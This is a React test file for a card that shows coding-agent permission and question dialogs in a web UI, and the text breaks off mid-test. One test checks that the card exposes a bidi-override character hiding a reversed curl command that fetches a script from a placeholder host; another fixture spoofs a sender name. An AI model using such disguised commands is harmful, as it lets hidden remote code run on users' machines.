import { act, fireEvent, render, screen, within } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { type AgentPrompt, AgentRequestError } from '../hooks/use-mux-api'
import { PromptCard, WaitingCard } from './prompt-card'

const mockAnswer = vi.fn()
vi.mock('../hooks/use-mux-api', async (orig) => ({
  ...(await orig<typeof import('../hooks/use-mux-api')>()),
  answerAgentPrompt: (...a: unknown[]) => mockAnswer(...a),
}))
const mockHaptic = vi.fn()
vi.mock('../hooks/use-haptic', () => ({
  useHaptic: () => ({ trigger: mockHaptic, isSupported: true }),
}))

const permission: AgentPrompt = {
  promptId: 'id1',
  kind: 'permission',
  title: 'Bash command',
  body: 'touch a.txt\nDo you want to proceed?',
  options: [
    { index: 1, label: 'Yes' },
    {
      index: 2,
      label: 'Yes, and always allow',
      detail: 'access to /tmp from this project',
    },
    { index: 3, label: 'No' },
  ],
}

const showView = vi.fn()
const onAnswered = vi.fn()
const onChanged = vi.fn()

function renderCard(prompt: AgentPrompt, readOnly = false) {
  return render(
    <PromptCard
      paneId="%3"
      agentName="claude"
      prompt={prompt}
      readOnly={readOnly}
      showView={showView}
      onAnswered={onAnswered}
      onChanged={onChanged}
    />,
  )
}

const click = async (name: string | RegExp) => {
  await act(async () => {
    fireEvent.click(screen.getByRole('button', { name }))
  })
}

beforeEach(() => {
  vi.clearAllMocks()
  mockAnswer.mockResolvedValue(undefined)
})

describe('PromptCard', () => {
  it('shows the dialog with a button per option, labelled for screen readers', () => {
    renderCard(permission)
    const card = screen.getByRole('alertdialog', { name: 'Bash command' })
    expect(card).toHaveAccessibleDescription(
      /touch a\.txt\s+Do you want to proceed\?/,
    )
    expect(
      screen.getByRole('button', { name: /1\.\s*Yes$/ }),
    ).toBeInTheDocument()
    expect(
      screen.getByText('access to /tmp from this project'),
    ).toBeInTheDocument()
    // A refusing option is marked as such
    expect(screen.getByRole('button', { name: /3\.\s*No/ })).toHaveClass(
      'text-danger',
    )
    expect(screen.getByRole('button', { name: /1\.\s*Yes$/ })).not.toHaveClass(
      'text-danger',
    )
  })

  it("is framed as the composer is, or as a part of the overview queue's card", () => {
    const { unmount } = renderCard(permission)
    const card = screen.getByRole('alertdialog')
    expect(card).toHaveClass('rounded-panel')
    // In the strip where the composer was, in the chat's column
    expect(card.parentElement).toHaveClass('mx-auto', 'max-w-[960px]')
    expect(card.parentElement?.parentElement).toHaveClass('border-t')
    unmount()
    render(
      <PromptCard
        paneId="%3"
        agentName="claude"
        prompt={permission}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
        layout="wide"
      />,
    )
    const part = screen.getByRole('alertdialog')
    expect(part).not.toHaveClass('rounded-panel')
    expect(part).toHaveClass('border-t')
    // As wide as the overview's page, not the chat's column
    expect(part.parentElement).not.toHaveClass('mx-auto')
  })

  it('answers an option, then asks for a fresh poll with a light buzz', async () => {
    renderCard(permission)
    await click(/2\.\s*Yes, and always/)
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id1', 2)
    expect(mockHaptic).toHaveBeenCalledWith('light')
    expect(onAnswered).toHaveBeenCalled()
  })

  it('asks again before sending an option that trusts, and Back keeps it unsent', async () => {
    const trust: AgentPrompt = {
      promptId: 'id9',
      kind: 'trust',
      title: 'Hooks need review',
      body: '1 hook is new or changed.',
      options: [
        { index: 1, label: 'Review hooks' },
        { index: 2, label: 'Trust all and continue', grants: true },
        { index: 3, label: "Continue without trusting (hooks won't run)" },
      ],
    }
    const { rerender } = renderCard(trust)
    await click(/2\.\s*Trust all/)
    expect(mockAnswer).not.toHaveBeenCalled()
    expect(
      screen.getByText(/once trusted, Claude Code runs/),
    ).toHaveTextContent('“Trust all and continue”')
    // The other options are gone while it asks; Back has the focus
    expect(
      screen.queryByRole('button', { name: /1\.\s*Review hooks/ }),
    ).not.toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Back' })).toHaveFocus()
    await click('Back')
    expect(mockAnswer).not.toHaveBeenCalled()
    await click(/2\.\s*Trust all/)
    await click('Yes, trust')
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id9', 2)
    // An option that trusts nothing goes at once
    mockAnswer.mockClear()
    await click(/3\.\s*Continue without trusting/)
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id9', 3)
    // A new dialog never opens on the question asked for the last one
    await click(/2\.\s*Trust all/)
    rerender(
      <PromptCard
        paneId="%3"
        agentName="claude"
        prompt={{ ...trust, promptId: 'id10' }}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
      />,
    )
    expect(
      screen.getByRole('button', { name: /2\.\s*Trust all/ }),
    ).toBeInTheDocument()
  })

  describe('a held message from another session', () => {
    const held: AgentPrompt = {
      promptId: 'id5',
      kind: 'held',
      title: 'Held message from another session',
      body: 'PONG 42\n❯ 1. Yes',
      options: [
        {
          index: 1,
          label: 'Deny — drop it and tell the sender it was declined',
        },
        { index: 2, label: 'Deliver this message to Claude', grants: true },
      ],
      held: {
        from: 'uds:/run/x.sock (peer claims name: De\u202emo <b>)',
        reason: 'Your "crossSessionInbound" setting is "hold".',
        truncated: true,
        deliver: true,
      },
    }

    it('shows the sender and the message as plain text, and that it is cut', () => {
      const { container } = renderCard(held)
      const card = screen.getByRole('alertdialog', { name: held.title })
      expect(card).toHaveAccessibleDescription(
        /peer claims name: De⟨U\+202E⟩mo <b>\).*PONG 42.*only a part of this message/s,
      )
      expect(container.querySelector('b')).toBeNull()
      expect(card).toHaveTextContent('"crossSessionInbound" setting is "hold"')
      // What the message draws is no button
      expect(screen.queryByRole('button', { name: /Yes/ })).toBeNull()
      expect(screen.queryByText(/always/i)).toBeNull()
    })

    it('denies or delivers with one tap each', async () => {
      renderCard(held)
      const deny = screen.getByRole('button', { name: /1\.\s*Deny/ })
      expect(deny).toHaveClass('text-danger')
      await click(/1\.\s*Deny/)
      expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id5', 1)
      await click(/2\.\s*Deliver this message/)
      expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id5', 2)
    })

    it('leaves delivering to the terminal where the server refuses it', () => {
      renderCard({
        ...held,
        held: { from: 'uds:/run/x.sock' },
      })
      expect(screen.queryByRole('button', { name: /Deliver/ })).toBeNull()
      expect(screen.getByRole('button', { name: /Deny/ })).toBeInTheDocument()
      expect(screen.getByText(/To deliver it, use the terminal/)).toBeVisible()
      expect(screen.queryByText(/only a part of this message/)).toBeNull()
    })

    it('delivers a long message only once it is read whole', async () => {
      const height = vi
        .spyOn(HTMLElement.prototype, 'scrollHeight', 'get')
        .mockReturnValue(500)
      try {
        renderCard(held)
        expect(screen.getByRole('button', { name: /Deliver/ })).toBeDisabled()
        expect(screen.getByRole('button', { name: /Deny/ })).toBeEnabled()
        await click('Show all')
        expect(screen.getByRole('button', { name: /Deliver/ })).toBeEnabled()
      } finally {
        height.mockRestore()
      }
    })

    it('says an identical dialog shows, also once it can be answered', async () => {
      mockAnswer.mockRejectedValueOnce(
        new AgentRequestError(502, 'held_same_dialog', 'x'),
      )
      const { rerender } = renderCard(held)
      await click(/1\.\s*Deny/)
      const said =
        /The answer was sent\. An identical dialog is showing: it may be a second message/
      expect(screen.getByText(said)).toBeInTheDocument()
      expect(screen.queryByText(/dialog is still open/)).toBeNull()
      expect(onAnswered).toHaveBeenCalled()
      const next = (prompt: AgentPrompt) =>
        rerender(
          <PromptCard
            paneId="%3"
            agentName="claude"
            prompt={prompt}
            readOnly={false}
            showView={showView}
            onAnswered={onAnswered}
            onChanged={onChanged}
          />,
        )
      // The server gives the dialog no id for a while: no button to press
      next({ ...held, promptId: undefined })
      expect(screen.queryByRole('button', { name: /Deny/ })).toBeNull()
      expect(screen.getByText(said)).toBeInTheDocument()
      next({ ...held, promptId: 'id6' })
      expect(screen.getByText(said)).toBeInTheDocument()
      await click(/1\.\s*Deny/)
      expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id6', 1)
    })

    it('has no button for a view-only role, whose card names no sender', () => {
      renderCard(
        { kind: 'held', title: 'Held message from another session' },
        true,
      )
      expect(
        screen.getByRole('region', { name: held.title }),
      ).toBeInTheDocument()
      expect(screen.queryByRole('button')).toBeNull()
      expect(screen.queryByText(/^From/)).toBeNull()
    })
  })

  it('Cancel sends Esc', async () => {
    renderCard(permission)
    await click('Cancel (Esc)')
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id1', 'cancel')
  })

  it('locks the buttons while answering', async () => {
    let resolve!: () => void
    mockAnswer.mockImplementation(
      () =>
        new Promise<void>((r) => {
          resolve = r
        }),
    )
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(screen.getByRole('button', { name: /3\.\s*No/ })).toBeDisabled()
    expect(screen.getByRole('button', { name: 'Cancel (Esc)' })).toBeDisabled()
    await act(async () => resolve())
    expect(screen.getByRole('button', { name: /3\.\s*No/ })).not.toBeDisabled()
  })

  it('a changed screen replaces the card and says why', async () => {
    const next = { ...permission, promptId: 'id2', body: 'rm -rf build' }
    mockAnswer.mockRejectedValue(
      new AgentRequestError(409, 'prompt_changed', 'x', { prompt: next }),
    )
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(onChanged).toHaveBeenCalledWith(next)
    expect(
      screen.getByText('The screen changed; check the dialog again.'),
    ).toBeInTheDocument()
    expect(onAnswered).not.toHaveBeenCalled()
  })

  it('a changed screen with no dialog left clears the card', async () => {
    mockAnswer.mockRejectedValue(
      new AgentRequestError(409, 'prompt_changed', 'x'),
    )
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(onChanged).toHaveBeenCalledWith(null)
  })

  it('tells onSent only of an answer that reached the pane', async () => {
    const onSent = vi.fn()
    const { unmount } = render(
      <PromptCard
        paneId="%3"
        prompt={permission}
        showView={showView}
        onAnswered={onAnswered}
        onSent={onSent}
        onChanged={onChanged}
      />,
    )
    await click(/1\.\s*Yes$/)
    expect(onSent).toHaveBeenCalledTimes(1)
    unmount()
    mockAnswer.mockRejectedValue(new AgentRequestError(500, '', 'x'))
    render(
      <PromptCard
        paneId="%3"
        prompt={permission}
        showView={showView}
        onAnswered={onAnswered}
        onSent={onSent}
        onChanged={onChanged}
      />,
    )
    await click(/1\.\s*Yes$/)
    expect(onSent).toHaveBeenCalledTimes(1)
  })

  it('tells onSending of a choice before its reply, whatever the reply', async () => {
    const onSending = vi.fn()
    mockAnswer.mockImplementation(async () => {
      expect(onSending).toHaveBeenCalledTimes(1)
      throw new AgentRequestError(500, '', 'x')
    })
    render(
      <PromptCard
        paneId="%3"
        prompt={permission}
        showView={showView}
        onAnswered={onAnswered}
        onSending={onSending}
        onChanged={onChanged}
      />,
    )
    await click(/1\.\s*Yes$/)
    expect(mockAnswer).toHaveBeenCalledTimes(1)
    expect(onSending).toHaveBeenCalledTimes(1)
  })

  it('Zellij busy: nothing was sent, the buttons stay to try again', async () => {
    mockAnswer.mockRejectedValue(new AgentRequestError(503, 'busy', 'x'))
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(screen.getByText('Zellij is busy; try again.')).toBeInTheDocument()
    // Part of it may have gone in: the dialog is read again
    expect(onAnswered).toHaveBeenCalled()
    expect(screen.getByRole('button', { name: /1\.\s*Yes$/ })).toBeEnabled()
  })

  it('a Claude Code question held for its hook: previews, its own cancel, answered elsewhere', async () => {
    mockAnswer.mockRejectedValue(
      new AgentRequestError(409, 'prompt_answered_elsewhere', 'x'),
    )
    renderCard({
      promptId: 'h1',
      kind: 'select',
      hook: true,
      title: 'Layout',
      body: 'Which layout?',
      options: [
        { index: 1, label: 'List', preview: '- a\n- b' },
        { index: 2, label: 'Grid' },
      ],
      freeText: { index: 3, label: 'Type something else' },
    })
    expect(screen.getByText(/- a/).tagName).toBe('PRE')
    expect(
      screen.getByRole('button', { name: 'Answer in the terminal' }),
    ).toBeInTheDocument()
    await click(/1\.\s*List/)
    expect(
      screen.getByText('This question was already answered in the terminal.'),
    ).toBeInTheDocument()
    expect(onAnswered).toHaveBeenCalled()
  })

  it('a form held for the hook sends its notes with the answer', async () => {
    renderCard({
      promptId: 'h2',
      kind: 'form',
      hook: true,
      title: 'Color',
      fields: [
        {
          key: 'q0',
          type: 'string',
          title: 'Color',
          notes: true,
          options: [{ value: 'Blue', label: 'Blue' }],
        },
      ],
    })
    // One tab a question, the headers joined only read out
    expect(screen.getByRole('tab', { name: 'Color' })).toHaveAttribute(
      'aria-selected',
      'true',
    )
    expect(screen.getByText('Color', { selector: 'p' })).toHaveClass('sr-only')
    fireEvent.click(screen.getByRole('button', { name: 'Add a note' }))
    fireEvent.change(screen.getByLabelText('Note for Color'), {
      target: { value: 'calm' },
    })
    // Picked: on to the tab that sends
    fireEvent.click(screen.getByRole('radio', { name: 'Blue' }))
    expect(screen.getByRole('tab', { name: 'Submit' })).toHaveAttribute(
      'aria-selected',
      'true',
    )
    expect(screen.getByText('Note: calm')).toBeVisible()
    await click('Send')
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'h2', {
      answer: { q0: 'Blue' },
      notes: { q0: 'calm' },
    })
  })

  it('an id already used (another device answered) polls again', async () => {
    mockAnswer.mockRejectedValue(
      new AgentRequestError(409, 'prompt_expired', 'x'),
    )
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(
      screen.getByText('This dialog was already answered.'),
    ).toBeInTheDocument()
    expect(onAnswered).toHaveBeenCalled()
  })

  it.each([
    [
      new AgentRequestError(
        502,
        'answer_not_confirmed',
        'the key was sent but the dialog is still open',
      ),
      'The answer was sent but the dialog is still open; check it in the terminal.',
    ],
    [
      new TypeError('Failed to fetch'),
      'Could not confirm the answer; check the dialog.',
    ],
  ])('other failures say so (%s)', async (err, shown) => {
    mockAnswer.mockRejectedValue(err)
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(screen.getByText(shown)).toBeInTheDocument()
  })

  it('says when Claude Code blocks the request by itself', () => {
    const text =
      'Claude Code blocks this request by itself if it is not answered soon.'
    const { rerender } = renderCard(permission)
    expect(screen.queryByText(text)).not.toBeInTheDocument()
    rerender(
      <PromptCard
        paneId="%3"
        agentName="claude"
        prompt={{ ...permission, autoBlock: true }}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
      />,
    )
    expect(screen.getByText(text)).toBeInTheDocument()
  })

  it('every card has the way to the terminal', () => {
    renderCard(permission)
    fireEvent.click(screen.getByRole('button', { name: 'Open terminal' }))
    expect(showView).toHaveBeenCalledWith('terminal')
  })

  it('an unsupported dialog shows its content and only the terminal', () => {
    renderCard({
      kind: 'unsupported',
      title: '←  ☐ Size  ☐ Drink  ✔ Submit  →',
      body: 'What size?',
    })
    expect(screen.getByText('What size?')).toBeInTheDocument()
    expect(
      screen.getByText('Answer this dialog in the terminal.'),
    ).toBeInTheDocument()
    // Only the terminal, and folding the card
    expect(
      screen
        .getAllByRole('button')
        .map((b) => b.getAttribute('aria-label') ?? b.textContent),
    ).toEqual(['Fold the question', 'Open terminal'])
  })

  it('after its own answer, the same dialog without an id says the answer was sent', async () => {
    const { rerender } = renderCard(permission)
    await click(/1\.\s*Yes$/)
    rerender(
      <PromptCard
        paneId="%3"
        prompt={{ ...permission, promptId: undefined }}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
      />,
    )
    expect(screen.getByText('Answer sent…')).toBeInTheDocument()
  })

  it('failures read the dialog again', async () => {
    mockAnswer.mockRejectedValue(new TypeError('Failed to fetch'))
    renderCard(permission)
    await click(/1\.\s*Yes$/)
    expect(onAnswered).toHaveBeenCalled()
  })

  it('option buttons grow with their content (no fixed 44px height)', () => {
    renderCard(permission)
    const b = screen.getByRole('button', { name: /2\.\s*Yes, and always/ })
    expect(b).toHaveClass('pointer-coarse:min-h-touch')
    expect(b.className).not.toMatch(/(^|\s)(pointer-coarse:)?h-(9|touch)(\s|$)/)
  })

  it('a dialog whose id was just used waits without buttons', () => {
    renderCard({ ...permission, promptId: undefined })
    // Not this card's answer: just waiting
    expect(screen.getByText('Waiting for Claude Code…')).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: /Yes/ })).toBeNull()
  })

  it("waits for the pane's agent by name", () => {
    render(
      <PromptCard
        paneId="%3"
        agentName="codex"
        prompt={{ ...permission, promptId: undefined }}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
      />,
    )
    expect(screen.getByText('Waiting for Codex…')).toBeInTheDocument()
  })

  it('view-only shows the dialog, with no button at all', () => {
    renderCard(permission, true)
    expect(
      screen.getByRole('region', { name: 'Bash command' }),
    ).toBeInTheDocument()
    expect(screen.queryByRole('button')).toBeNull()
    expect(screen.queryByText('Answer sent…')).toBeNull()
  })

  it('marks the characters that reorder or hide text in what the agent shows', () => {
    // U+202E makes the tail read backwards: the command that runs differs
    // from the one the card would show
    const rlo = '\u202e'
    renderCard({
      ...permission,
      title: `Bash ${rlo}command`,
      body: `echo ok #${rlo};hs.lim/ve.x//:sptth lruc\u202c\nDo you want to proceed?`,
      options: [
        { index: 1, label: `Yes${rlo}` },
        { index: 2, label: 'Yes, and always allow', detail: `for${rlo} ls` },
        { index: 3, label: 'No' },
      ],
      steps: [{ label: `Tab${rlo}`, current: true }],
    })
    const card = screen.getByRole('alertdialog')
    expect(card.textContent).not.toMatch(/[\u202a-\u202e\u2066-\u2069]/)
    expect(card.textContent).toContain('echo ok #⟨U+202E⟩;hs.lim')
    expect(card.textContent).toContain('lruc⟨U+202C⟩')
    expect(card.textContent).toContain('Bash ⟨U+202E⟩command')
    expect(card.textContent).toContain('Yes⟨U+202E⟩')
    expect(card.textContent).toContain('for⟨U+202E⟩ ls')
    expect(card.textContent).toContain('Tab⟨U+202E⟩')
    // The body keeps its lines
    expect(screen.getByText(/Do you want to proceed\?/).textContent).toContain(
      '\n',
    )
  })

  it('a dialog without a title or body still reads', () => {
    renderCard({ kind: 'unsupported', title: '' }, true)
    expect(
      screen.getByRole('region', { name: 'Claude Code is asking' }),
    ).not.toHaveAttribute('aria-describedby')
  })
})

describe('PromptCard with several questions', () => {
  const tab: AgentPrompt = {
    promptId: 'id2',
    kind: 'select',
    title: 'Which drink do you prefer?',
    options: [
      { index: 1, label: 'Tea' },
      { index: 2, label: 'Coffee' },
      { index: 4, label: 'Chat about this' },
    ],
    steps: [
      { label: 'Size', answered: true },
      { label: 'Drink', current: true },
      { label: 'Submit' },
    ],
  }

  it('shows the tabs as steps, the open one current', () => {
    renderCard(tab)
    const steps = screen.getByRole('list', { name: 'Questions' })
    const items = Array.from(steps.querySelectorAll('li'))
    expect(items.map((li) => li.textContent)).toEqual([
      'Size (answered)',
      'Drink',
      'Submit',
    ])
    expect(items[1]).toHaveAttribute('aria-current', 'step')
    expect(items[0]).not.toHaveAttribute('aria-current')
  })

  it('answers the open tab with its digit, Chat about this included', async () => {
    renderCard(tab)
    await click(/4\.\s*Chat about this/)
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id2', 4)
    expect(onAnswered).toHaveBeenCalled()
  })

  it('another step is a button that opens that tab; the open one is not', async () => {
    renderCard(tab)
    const steps = screen.getByRole('list', { name: 'Questions' })
    expect(within(steps).queryByRole('button', { name: 'Drink' })).toBeNull()
    await act(async () => {
      fireEvent.click(
        within(steps).getByRole('button', { name: /Size \(answered\)/ }),
      )
    })
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id2', { step: 0 })
    await act(async () => {
      fireEvent.click(within(steps).getByRole('button', { name: 'Submit' }))
    })
    expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id2', { step: 2 })
  })

  it('steps are not buttons without an answerable card', () => {
    renderCard(tab, true)
    expect(
      within(screen.getByRole('list', { name: 'Questions' })).queryAllByRole(
        'button',
      ),
    ).toHaveLength(0)
  })

  it('a multiSelect tab toggles options and moves on with Next', async () => {
    renderCard({
      promptId: 'id3',
      kind: 'multiselect',
      title: 'Which extras would you like?',
      options: [
        { index: 1, label: 'Sugar' },
        { index: 2, label: 'Milk', checked: true },
        { index: 4, label: 'Chat about this' },
      ],
      steps: [{ label: 'Extras', current: true }, { label: 'Submit' }],
    })
    expect(screen.getByRole('button', { name: /1\.\s*Sugar/ })).toHaveAttribute(
      'aria-pressed',
      'false',
    )
    expect(screen.getByRole('button', { name: /2\.\s*Milk/ })).toHaveAttribute(
      'aria-pressed',
      'true',
    )
    // Chat about this is not an option to tick
    expect(
      screen.getByRole('button', { name: /4\.\s*Chat about this/ }),
    ).not.toHaveAttribute('aria-pressed')
    await click(/1\.\s*Sugar/)
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id3', 1)
    await click('Next')
    expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id3', 'next')
  })

  it('one multiSelect question without tabs is sent with Send', async () => {
    renderCard({
      promptId: 'id4',
      kind: 'multiselect',
      title: 'Pets',
      body: 'Which pets?',
      options: [
        { index: 1, label: 'Cat' },
        { index: 2, label: 'Dog', checked: true },
      ],
    })
    expect(screen.queryByRole('button', { name: 'Next' })).toBeNull()
    await click('Send')
    expect(mockAnswer).toHaveBeenLastCalledWith('%3', 'id4', 'next')
  })

  it('a toggle keeps the focus once sent', async () => {
    renderCard({
      promptId: 'id3',
      kind: 'multiselect',
      title: 'Which extras would you like?',
      options: [
        { index: 1, label: 'Sugar' },
        { index: 2, label: 'Milk' },
      ],
      steps: [{ label: 'Extras', current: true }, { label: 'Submit' }],
    })
    const sugar = screen.getByRole('button', { name: /1\.\s*Sugar/ })
    sugar.focus()
    await click(/1\.\s*Sugar/)
    expect(sugar).toHaveFocus()
  })

  it('a tab that did not open says so and shows the dialog on screen', async () => {
    const now = { ...tab, promptId: 'id9' }
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(502, 'step_not_confirmed', 'x', { prompt: now }),
    )
    renderCard(tab)
    await act(async () => {
      fireEvent.click(
        within(screen.getByRole('list', { name: 'Questions' })).getByRole(
          'button',
          { name: 'Submit' },
        ),
      )
    })
    expect(
      screen.getByText('That tab did not open; check the dialog.'),
    ).toBeInTheDocument()
    expect(onChanged).toHaveBeenCalledWith(now)
    // No dialog left on screen clears the card
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(502, 'step_not_confirmed', 'x'),
    )
    await act(async () => {
      fireEvent.click(
        within(screen.getByRole('list', { name: 'Questions' })).getByRole(
          'button',
          { name: 'Submit' },
        ),
      )
    })
    expect(onChanged).toHaveBeenLastCalledWith(null)
  })

  it('a single-choice tab has no Next and no pressed state', () => {
    renderCard(tab)
    expect(screen.queryByRole('button', { name: 'Next' })).toBeNull()
    expect(
      screen.getByRole('button', { name: /1\.\s*Tea/ }),
    ).not.toHaveAttribute('aria-pressed')
  })

  it('a single question has no steps', () => {
    renderCard(permission)
    expect(screen.queryByRole('list', { name: 'Questions' })).toBeNull()
  })
})

describe('PromptCard free-text answer', () => {
  const question: AgentPrompt = {
    promptId: 'id3',
    kind: 'select',
    title: 'Color Theme',
    body: 'Which color theme do you prefer?',
    options: [
      { index: 1, label: 'Red' },
      { index: 2, label: 'Blue' },
      { index: 4, label: 'Chat about this' },
    ],
    freeText: { index: 3, label: 'Type something.' },
  }
  const field = () => screen.getByRole('textbox', { name: 'Your answer' })
  const type = (value: string) =>
    fireEvent.change(field(), { target: { value } })
  const open = async () => {
    renderCard(question)
    await click(/3\.\s*Other…/)
  }

  it('offers Other… only on an answerable card with a free-text option', () => {
    const { unmount } = renderCard(question)
    expect(
      screen.getByRole('button', { name: /3\.\s*Other…/ }),
    ).toBeInTheDocument()
    unmount()
    const { unmount: u2 } = renderCard(question, true)
    expect(screen.queryByRole('button', { name: /Other…/ })).toBeNull()
    u2()
    renderCard({ ...question, freeText: undefined })
    expect(screen.queryByRole('button', { name: /Other…/ })).toBeNull()
  })

  it('opens a field, focused, and sends the text typed', async () => {
    await open()
    expect(field()).toHaveFocus()
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled()
    type('   ')
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled()
    type('Tím nhạt')
    await click('Send')
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id3', { text: 'Tím nhạt' })
    expect(onAnswered).toHaveBeenCalled()
    // Sent: the field closes
    expect(screen.queryByRole('textbox')).toBeNull()
  })

  it('Enter in the field sends; an empty one sends nothing', async () => {
    await open()
    await act(async () => {
      fireEvent.submit(field())
    })
    expect(mockAnswer).not.toHaveBeenCalled()
    type('Purple')
    await act(async () => {
      fireEvent.submit(field())
    })
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id3', { text: 'Purple' })
  })

  it('Cancel closes the field without sending anything', async () => {
    await open()
    type('Purple')
    await click('Cancel')
    expect(screen.queryByRole('textbox')).toBeNull()
    expect(mockAnswer).not.toHaveBeenCalled()
    // Reopened, it starts empty
    await click(/3\.\s*Other…/)
    expect(field()).toHaveValue('')
  })

  it('text over the limit is refused before sending', async () => {
    await open()
    type('ạ'.repeat(342)) // 3 bytes each
    expect(field()).toHaveAttribute('aria-invalid', 'true')
    expect(field()).toHaveAccessibleDescription(/limit is 1024 bytes/)
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled()
    await act(async () => {
      fireEvent.submit(field())
    })
    expect(mockAnswer).not.toHaveBeenCalled()
  })

  it('a refused text keeps the field to fix it', async () => {
    await open()
    type('a\tb')
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(400, 'invalid_text', 'control'),
    )
    await click('Send')
    expect(
      screen.getByText(
        'The answer cannot hold line breaks or control characters.',
      ),
    ).toBeInTheDocument()
    expect(field()).toHaveValue('a\tb')
    expect(onAnswered).not.toHaveBeenCalled()
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(413, 'text_too_long', 'long', { limit: 512 }),
    )
    await click('Send')
    expect(
      screen.getByText('The answer is too long: the limit is 512 bytes.'),
    ).toBeInTheDocument()
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(413, 'text_too_long', 'long'),
    )
    await click('Send')
    expect(
      screen.getByText('The answer is too long: the limit is 1024 bytes.'),
    ).toBeInTheDocument()
    // Cancel clears the notice with the field
    await click('Cancel')
    expect(screen.queryByText(/too long/)).toBeNull()
  })

  it('text that did not show says to check the terminal', async () => {
    await open()
    type('Purple')
    mockAnswer.mockRejectedValueOnce(
      new AgentRequestError(502, 'text_not_confirmed', 'no'),
    )
    await click('Send')
    expect(
      screen.getByText(
        'The text may be in the dialog but was not sent; check it in the terminal.',
      ),
    ).toBeInTheDocument()
    expect(onAnswered).toHaveBeenCalled()
  })

  it('sits where the terminal draws it, above Chat about this', () => {
    renderCard(question)
    const rows = screen.getAllByRole('button', { name: /^\d\./ })
    const names = ['1.Red', '2.Blue', '3.Other…', '4.Chat about this']
    expect(rows).toHaveLength(names.length)
    rows.forEach((row, i) => {
      expect(row).toHaveAccessibleName(names[i])
    })
  })

  it('a new id closes the field: the text was for the last dialog', async () => {
    const { rerender } = renderCard(question)
    await click(/3\.\s*Other…/)
    type('Purple')
    const card = (p: AgentPrompt) => (
      <PromptCard
        paneId="%3"
        prompt={p}
        showView={showView}
        onAnswered={onAnswered}
        onChanged={onChanged}
      />
    )
    // The same dialog polled again keeps it
    rerender(card({ ...question }))
    expect(field()).toHaveValue('Purple')
    rerender(card({ ...question, promptId: 'id4' }))
    expect(screen.queryByRole('textbox')).toBeNull()
  })

  it('locks the field while sending', async () => {
    let resolve: () => void = () => {}
    mockAnswer.mockReturnValueOnce(
      new Promise<void>((r) => {
        resolve = r
      }),
    )
    await open()
    type('Purple')
    fireEvent.click(screen.getByRole('button', { name: 'Send' }))
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled()
    expect(screen.getByRole('button', { name: 'Cancel' })).toBeDisabled()
    await act(async () => resolve())
  })
})

describe('PromptCard that may not hold the whole dialog', () => {
  const text =
    'This card may not show everything. Check the terminal before you accept.'
  const cut: AgentPrompt = { ...permission, cut: true }
  const card = (
    prompt: AgentPrompt,
    props: Partial<Parameters<typeof PromptCard>[0]> = {},
  ) => (
    <PromptCard
      paneId="%3"
      agentName="claude"
      prompt={prompt}
      showView={showView}
      onAnswered={onAnswered}
      onChanged={onChanged}
      {...props}
    />
  )

  it('says so, and only then', () => {
    const { rerender } = renderCard(permission)
    expect(screen.queryByText(text)).toBeNull()
    rerender(card(cut))
    expect(screen.getByText(text)).toBeInTheDocument()
  })

  it('stays in sight, out of the part of the card that scrolls', () => {
    renderCard(cut)
    const notice = screen.getByText(text)
    expect(notice.closest('.overflow-y-auto')).toBeNull()
    expect(
      screen
        .getByRole('button', { name: /1\.\s*Yes$/ })
        .closest('.overflow-y-auto'),
    ).not.toBeNull()
  })

  it('its one way to the terminal is in the warning', () => {
    renderCard(cut)
    const open = screen.getByRole('button', { name: 'Open terminal' })
    expect(open.closest('[data-variant="warning"]')).toHaveTextContent(text)
    fireEvent.click(open)
    expect(showView).toHaveBeenCalledWith('terminal')
  })

  it('a screen reader hears it with the card and on each option that accepts', () => {
    renderCard(cut)
    expect(screen.getByRole('alertdialog')).toHaveAccessibleDescription(
      /^This card may not show everything\..*touch a\.txt/,
    )
    for (const name of [/1\.\s*Yes$/, /2\.\s*Yes, and always/]) {
      expect(screen.getByRole('button', { name })).toHaveAccessibleDescription(
        text,
      )
    }
    expect(
      screen.getByRole('button', { name: /3\.\s*No/ }),
    ).not.toHaveAccessibleDescription()
  })

  it('Yes is sent with one tap, as on any card', async () => {
    renderCard(cut)
    await click(/1\.\s*Yes$/)
    expect(mockAnswer).toHaveBeenCalledTimes(1)
    expect(mockAnswer).toHaveBeenCalledWith('%3', 'id1', 1)
  })

  it('an update that marks the same dialog keeps the card, its focus and its fold', async () => {
    const { rerender } = renderCard(permission)
    const yes = screen.getByRole('button', { name: /1\.\s*Yes$/ })
    yes.focus()
    rerender(card(cut))
